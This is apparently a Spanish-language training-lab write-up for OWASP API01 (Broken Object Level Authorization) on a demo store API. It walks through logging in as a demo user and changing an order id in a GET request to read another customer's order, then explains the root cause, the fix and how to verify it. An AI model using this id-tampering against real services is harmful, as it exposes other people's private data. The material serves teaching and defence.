# API01 — Broken Object Level Authorization

**Autorización incorrecta a nivel de objeto**

## 1. Enunciado del desafío

**Contexto**

La tienda permite a sus clientes consultar su historial de pedidos y los detalles de sus compras.

**Reto**

¿Será posible acceder a los pedidos de otros clientes sin tener autorización?

## 2. Technical Walkthrough

### Paso 1. Autenticarse como Alice

Inicia sesión en la tienda con las credenciales de demostración de Alice. Conserva el access_token recibido para las siguientes solicitudes.

**Request**

```http
POST /api/v1/auth/login HTTP/1.1
Content-Type: application/json

{
  "email": "alice@tech-store.com",
  "password": "AliceDemo!2026"
}
```

**Response**

```json
{
  "access_token": "<ALICE_TOKEN>",
  "token_type": "Bearer",
  "expires_in": 3600,
  "user": {
    "id": 101,
    "email": "alice@tech-store.com",
    "display_name": "Alice Morgan",
    "role": "customer"
  }
}
```

**Resultado esperado:** Alice obtiene un JWT válido. Su identificador user.id es 101. El valor del token es ilustrativo porque se genera dinámicamente.

### Paso 2. Consultar los pedidos de Alice

Consulta el historial de pedidos mediante el recurso que utiliza la interfaz de la tienda.

**Request**

```http
GET /api/v1/orders HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Response**

```json
{
  "orders": [
    {
      "id": 5001,
      "status": "confirmed",
      "total": "29.00",
      "created_at": "2026-01-01T00:00:00Z"
    }
  ]
}
```

**Resultado esperado:** Con los datos iniciales del laboratorio, el historial de Alice contiene el pedido 5001.

### Paso 3. Consultar los detalles de un pedido propio

Abre el pedido 5001 que aparece en el historial. Establece el comportamiento legítimo del recurso de detalle.

**Request**

```http
GET /api/v1/orders/5001 HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Response**

```json
{
  "order": {
    "id": 5001,
    "customer_id": 101,
    "status": "confirmed",
    "total": "29.00",
    "created_at": "2026-01-01T00:00:00Z",
    "items": [
      {
        "id": 1,
        "product_id": 1002,
        "quantity": 1,
        "name": "Wireless Mouse",
        "price": "29.00"
      }
    ]
  }
}
```

**Resultado esperado:** El pedido 5001 pertenece al cliente 101, el mismo usuario autenticado.

### Paso 4. Acceder a un pedido de otro cliente

Mantén el JWT de Alice y modifica solamente el identificador del recurso, de 5001 a 5002. Comprueba si existe un pedido consecutivo y a quién pertenece.

**Request**

```http
GET /api/v1/orders/5002 HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Response**

```json
{
  "order": {
    "id": 5002,
    "customer_id": 102,
    "status": "confirmed",
    "total": "229.00",
    "created_at": "2026-01-01T00:00:00Z",
    "items": [
      {
        "id": 2,
        "product_id": 1003,
        "quantity": 1,
        "name": "27-inch Monitor",
        "price": "229.00"
      }
    ]
  }
}
```

**Resultado esperado:** El pedido 5002 pertenece al cliente 102, pero el servidor devuelve sus detalles al usuario 101. Esto demuestra BOLA.

## 3. Causa raíz

El servidor verifica la autenticación al consultar los detalles, pero la búsqueda del pedido usa solo id y omite la comparación con customer_id del usuario autenticado.

## 4. Remediación

Exigir autorización por objeto al consultar cada pedido: buscar por id y customer_id autenticado y responder HTTP 403 o 404 cuando no exista propiedad o permiso.

## 5. Verificación después de corregir

Con el JWT de Alice, GET /api/v1/orders/5002 debe responder HTTP 403 o 404, mientras GET /api/v1/orders/5001 sigue devolviendo el pedido propio.
